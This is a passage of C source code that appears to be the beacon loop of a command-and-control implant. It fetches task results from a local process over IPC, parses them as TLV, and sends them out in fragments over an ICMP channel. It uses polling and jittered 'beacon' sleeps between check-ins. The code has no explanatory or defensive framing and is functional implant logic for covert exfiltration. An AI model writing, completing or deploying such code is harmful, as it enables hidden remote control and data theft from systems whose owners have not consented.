                uint8_t *rr = build_ipc_msg(IPC_MSG_RESULT_REQ, ipc_seq++, NULL, 0, &rr_len);
                ipc_send_frame(ipc_fd, rr, (uint32_t)rr_len);
                free(rr);

                uint8_t *resp = NULL;
                uint32_t resp_len = 0;
                if (ipc_recv_frame(ipc_fd, &resp, &resp_len) != 0)
                    break;

                uint8_t *result_data = NULL;
                size_t result_len = 0;
                if (resp && resp_len >= 5) {
                    tlv_entry_t msg;
                    const uint8_t *rpp = resp;
                    size_t rr2 = resp_len;
                    if (tlv_iter_next(&rpp, &rr2, &msg) == 0 && msg.is_parent) {
                        const uint8_t *cp = msg.data;
                        size_t cr = msg.length;
                        tlv_entry_t ce;
                        while (tlv_iter_next(&cp, &cr, &ce) == 0) {
                            if (ce.type == (IPC_CHILD_DATA & 0x7F) && ce.length > 0) {
                                result_data = ce.data;
                                result_len = ce.length;
                                break;
                            }
                        }
                    }
                }

                if (result_data && result_len > 0) {
                    send_fragmented(&session, &icmp, MSG_RESULT,
                                    result_data, (uint32_t)result_len);
                    free(resp);
                    consecutive_empty = 0;
                    usleep(50 * 1000);
                    continue;
                }

                free(resp);
                consecutive_empty++;
                if (consecutive_empty >= 2) break;
                usleep(poll_delay_ms * 1000);
            }
        }

        /* Beacon sleep */
        usleep(jittered_sleep_ms(&config) * 1000);
    }

    free(reasm_buf);
    icmp_close(&icmp);
    close(ipc_fd);
}
